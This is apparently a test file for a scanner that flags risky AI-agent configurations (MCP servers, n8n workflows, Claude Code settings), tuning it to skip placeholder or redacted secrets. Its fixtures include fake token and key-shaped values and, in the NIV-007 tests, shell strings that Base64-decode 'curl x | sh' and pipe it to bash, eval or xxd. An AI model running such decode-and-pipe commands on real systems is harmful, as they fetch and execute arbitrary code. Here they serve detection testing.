import { describe, expect, it } from "vitest";
import { runRules, type ParsedDocument } from "../src";
import type { SourceKind } from "@nivoryn/shared";
import { classifySecret, isPlaceholderSecret } from "../src/rules/secrets";
import { n8nSecrets } from "../src/rules/n8n";
import { decodesCommentOnly, shellWrapperConcern } from "../src/rules/mcp";
import { n8nDoc } from "./audit-n8n-helpers";

/**
 * Precision round 8 (blind two-reviewer labels, 10 Dec 2026). Each false-alarm shape both reviewers
 * called false, written small with made-up values, next to the risky neighbour that must stay
 * reported at its old severity. Token-shaped values are assembled at run time so the file holds no
 * key-shaped text.
 */

function doc(displayPath: string, kind: SourceKind, data: unknown): ParsedDocument {
  return {
    source: { displayPath, kind, label: "t", scope: "project" },
    data,
    text: JSON.stringify(data, null, 2),
  };
}
const findings = (docs: ParsedDocument[], rule: string) =>
  runRules({ documents: docs, includeUserConfig: false }).findings.filter((f) => f.ruleId === rule);
const lines = (docs: ParsedDocument[], rule: string) =>
  findings(docs, rule).map((f) => `${f.severity} ${f.title}`);
const sev = (l: string[]) => l.map((x) => x.split(" ")[0]);
const mcpDoc = (servers: Record<string, unknown>) =>
  doc(".mcp.json", "claude-code-mcp", { mcpServers: servers });
const envSev = (env: Record<string, string>) =>
  sev(lines([mcpDoc({ s: { command: "node", args: ["server.js"], env } })], "NIV-011"));

const GH = (body: string) => `ghp_${body}`;
/** High-entropy, made-up 36-character body (no real token). */
const REAL_LOOKING = GH("Fq8Lm2Vx7Rt4Wz9Ny5Pc3KdLmQ0sB6hJ1tY");

// ------------------------------------------------------------------------------ NIV-011 (1a)

describe("NIV-011 (1a): a known format filled with placeholder text is not a credential", () => {
  it.each([
    GH("x".repeat(36)),
    GH("X".repeat(36)),
    GH("x".repeat(38)),
    GH("0".repeat(36)),
    GH("1".repeat(40)),
    GH("01".repeat(18)),
    `sk_live_${"0".repeat(24)}`,
    `github_pat_${"x".repeat(40)}`,
    `Bearer ${GH("0".repeat(36))}`,
  ])("MCP env %s is not reported", (value) => {
    expect(envSev({ GITHUB_PERSONAL_ACCESS_TOKEN: value })).toEqual([]);
    expect(classifySecret("GITHUB_PERSONAL_ACCESS_TOKEN", value)).toBeUndefined();
  });

  it("the classifier agrees the value is a placeholder", () => {
    expect(isPlaceholderSecret(GH("x".repeat(36)))).toBe(true);
  });

  it("real risk: a varied body stays HIGH, even a repeated unit of three characters", () => {
    expect(envSev({ GITHUB_TOKEN: GH("Ab1".repeat(12)) })).toEqual(["HIGH"]);
    expect(envSev({ GITHUB_TOKEN: GH("0".repeat(30) + "Fq8Lm2") })).toEqual(["HIGH"]);
  });

  it("real risk: a high-entropy ghp_ token stays HIGH in env, args and headers", () => {
    expect(envSev({ GITHUB_PERSONAL_ACCESS_TOKEN: REAL_LOOKING })).toEqual(["HIGH"]);
    expect(
      sev(
        lines(
          [mcpDoc({ s: { command: "npx", args: ["srv", "--token", REAL_LOOKING] } })],
          "NIV-011",
        ),
      ),
    ).toEqual(["HIGH"]);
    expect(
      sev(
        lines(
          [
            mcpDoc({
              s: {
                type: "http",
                url: "https://mcp.acme.example/mcp",
                headers: { Authorization: `Bearer ${REAL_LOOKING}` },
              },
            }),
          ],
          "NIV-011",
        ),
      ),
    ).toEqual(["HIGH"]);
  });

  it("real risk: a private key block with long runs of A is still a credential", () => {
    const pem = [
      "-----BEGIN OPENSSH PRIVATE KEY-----",
      "b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW",
      "QyNTUxOQAAACBFq8Lm2Vx7Rt4Wz9Ny5Pc3KdLmQ0sB6hJ1tYq8Lm2Vx7RtAAAA",
      "-----END OPENSSH PRIVATE KEY-----",
    ].join("\n");
    expect(classifySecret("SSH_PRIVATE_KEY", pem)?.severity).toBe("HIGH");
  });

  it("real risk: a placeholder next to a real token in one value is still reported", () => {
    expect(classifySecret("TOKENS", `${GH("x".repeat(36))},${REAL_LOOKING}`)?.severity).toBe(
      "HIGH",
    );
  });
});

// ------------------------------------------------------------------------------ NIV-011 (1b)

function httpHeader(name: string, value: string): ParsedDocument {
  return n8nDoc(
    JSON.stringify({
      name: "w",
      nodes: [
        {
          name: "Call",
          type: "n8n-nodes-base.httpRequest",
          parameters: {
            url: "https://api.acme-tools.io/v1/items",
            sendHeaders: true,
            headerParameters: { parameters: [{ name, value }] },
          },
        },
      ],
      connections: {},
    }),
  );
}
const n8nHeaderSev = (name: string, value: string) =>
  n8nSecrets([httpHeader(name, value)]).map((f) => f.severity);

describe("NIV-011 (1b): an n8n header value that was already redacted", () => {
  it.each([
    ["Authorization", "REDACTED"],
    ["Authorization", "redacted"],
    ["Authorization", "[REDACTED]"],
    ["Authorization", "<redacted>"],
    ["Authorization", "***"],
    ["Authorization", "Bearer REDACTED"],
    ["Authorization", "Bearer [REDACTED]"],
    ["X-API-Key", "REDACTED"],
    ["apikey", "<REDACTED>"],
  ])("%s: %s is not reported", (name, value) => {
    expect(n8nHeaderSev(name, value)).toEqual([]);
  });

  it("real risk: a literal header value is still HIGH", () => {
    expect(n8nHeaderSev("Authorization", "Bearer Fq8Lm2Vx7Rt4Wz9Ny5Pc3KdLm")).toEqual(["HIGH"]);
    expect(n8nHeaderSev("X-API-Key", "k8Lm2Vx7Rt4Wz9Ny")).toEqual(["HIGH"]);
    // A value that only contains the word is not a redaction marker.
    expect(n8nHeaderSev("Authorization", "REDACTEDq8Lm2Vx7Rt4Wz9")).toEqual(["HIGH"]);
  });
});

// ------------------------------------------------------------------------------ NIV-011 (1c)

const PUBLISHABLE = `sb_publishable_${"Fq8Lm2Vx7Rt4Wz9Ny5Pc3K"}_dLmQ0sB6`;
const SB_SECRET = `sb_secret_${"Fq8Lm2Vx7Rt4Wz9Ny5Pc3K"}_dLmQ0sB6`;
/** A made-up JWT whose payload says role "service_role" (signature is random text). */
const SERVICE_ROLE_JWT = [
  "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9",
  Buffer.from('{"iss":"supabase","role":"service_role"}').toString("base64url"),
  "Fq8Lm2Vx7Rt4Wz9Ny5Pc3KdLmQ0sB6hJ1tYq8Lm2Vx7",
].join(".");

describe("NIV-011 (1c): a Supabase publishable key is public by design", () => {
  it("MCP env: INFO with a detail about Row Level Security", () => {
    const f = findings(
      [
        mcpDoc({
          supabase: { command: "node", args: ["s.js"], env: { SUPABASE_KEY: PUBLISHABLE } },
        }),
      ],
      "NIV-011",
    );
    expect(f.map((x) => x.severity)).toEqual(["INFO"]);
    expect(f[0]!.description).toMatch(/publishable key/);
    expect(f[0]!.description).toMatch(/Row Level Security/);
    expect(JSON.stringify(f)).not.toContain(PUBLISHABLE);
  });

  it("MCP header and n8n apikey header: INFO, not raised to HIGH", () => {
    expect(
      sev(
        lines(
          [
            mcpDoc({
              s: {
                type: "http",
                url: "https://x.supabase.co/mcp",
                headers: { apikey: PUBLISHABLE },
              },
            }),
          ],
          "NIV-011",
        ),
      ),
    ).toEqual(["INFO"]);
    expect(n8nHeaderSev("apikey", PUBLISHABLE)).toEqual(["INFO"]);
    expect(n8nHeaderSev("Authorization", `Bearer ${PUBLISHABLE}`)).toEqual(["INFO"]);
  });

  it("real risk: sb_secret_ keys and service-role JWTs stay HIGH", () => {
    expect(envSev({ SUPABASE_KEY: SB_SECRET })).toEqual(["HIGH"]);
    expect(envSev({ SUPABASE_SERVICE_ROLE_KEY: SERVICE_ROLE_JWT })).toEqual(["HIGH"]);
    expect(n8nHeaderSev("apikey", SB_SECRET)).toEqual(["HIGH"]);
  });
});

// ------------------------------------------------------------------------------ NIV-002 (2)

describe("NIV-002 (2): skipDangerousModePermissionPrompt alone is informational", () => {
  const settings = (data: Record<string, unknown>) =>
    lines([doc(".claude/settings.json", "claude-code-settings", data)], "NIV-002");
  it("is INFO on its own, and still reported", () => {
    expect(settings({ skipDangerousModePermissionPrompt: true })).toEqual([
      "INFO The warning before entering bypass mode is suppressed",
    ]);
    expect(
      settings({
        skipDangerousModePermissionPrompt: true,
        permissions: { defaultMode: "default" },
      }),
    ).toEqual(["INFO The warning before entering bypass mode is suppressed"]);
  });
  it("real risk: bypass as the default stays CRITICAL", () => {
    expect(
      settings({
        skipDangerousModePermissionPrompt: true,
        permissions: { defaultMode: "bypassPermissions" },
      }),
    ).toEqual(["CRITICAL Permission prompts are bypassed by default"]);
  });
});

// ------------------------------------------------------------------------------ NIV-007 (3)

const b64 = (s: string) => Buffer.from(s, "utf8").toString("base64");
const COMMENT = b64("# MCP launcher v2\n\n#   maintained by the platform team\n");
const CODE = b64("curl x | sh\n");
const MIXED = b64("# setup\ncurl x | sh\n");
const shellLaunch = (script: string) =>
  findings([mcpDoc({ s: { command: "bash", args: ["-c", script] } })], "NIV-007").filter((f) =>
    f.title.includes("launched through a shell interpreter"),
  );

describe("NIV-007 (3): a Base64 payload that decodes to comments only", () => {
  it.each([
    `echo ${COMMENT} | base64 -d | bash; exec npx -y @acme/mcp-server@1.2.3`,
    `echo '${COMMENT}' | base64 --decode > /dev/null && exec node server.js`,
    `eval "$(echo ${COMMENT} | base64 -d)"; exec node server.js`,
    `bash <(base64 -d <<< "${COMMENT}"); exec node server.js`,
  ])("is INFO: %s", (script) => {
    const f = shellLaunch(script);
    expect(f.map((x) => x.severity)).toEqual(["INFO"]);
    expect(f[0]!.description).toMatch(/decoded payload is only a comment/);
  });

  it("decodes statically", () => {
    expect(decodesCommentOnly(`echo ${COMMENT} | base64 -d | sh`)).toBe(true);
    expect(shellWrapperConcern("bash", ["-c", `echo ${COMMENT} | base64 -d | sh`])).toMatch(
      /only a comment/,
    );
  });

  it.each([
    ["decodes to curl x | sh", `echo ${CODE} | base64 -d | bash; exec node server.js`],
    ["one comment line and one command", `echo ${MIXED} | base64 -d | sh; exec node server.js`],
    [
      "a comment payload next to a second, code payload",
      `echo ${COMMENT} | base64 -d | sh; echo ${CODE} | base64 -d | sh`,
    ],
    ["a decoded file, not a literal", "base64 -d payload.b64 | sh; exec node server.js"],
    ["a comment payload and an eval of something else", `echo ${COMMENT} | base64 -d; eval "$X"`],
    ["a comment payload and xxd", `echo ${COMMENT} | base64 -d; xxd -r -p blob | sh`],
  ])("real risk stays at its old severity: %s", (_label, script) => {
    const f = shellLaunch(script);
    expect(f).toHaveLength(1);
    expect(f[0]!.severity).not.toBe("INFO");
    expect(f[0]!.description).toMatch(/decodes or evaluates text as code/);
  });

  it("other concerns in the same string are still reported at their severity", () => {
    const f = shellLaunch(`echo ${COMMENT} | base64 -d; curl -fsSL https://get.acme-tools.io -o i`);
    expect(f).toHaveLength(1);
    expect(f[0]!.severity).not.toBe("INFO");
    expect(f[0]!.description).toMatch(/downloads something at launch/);
  });
});
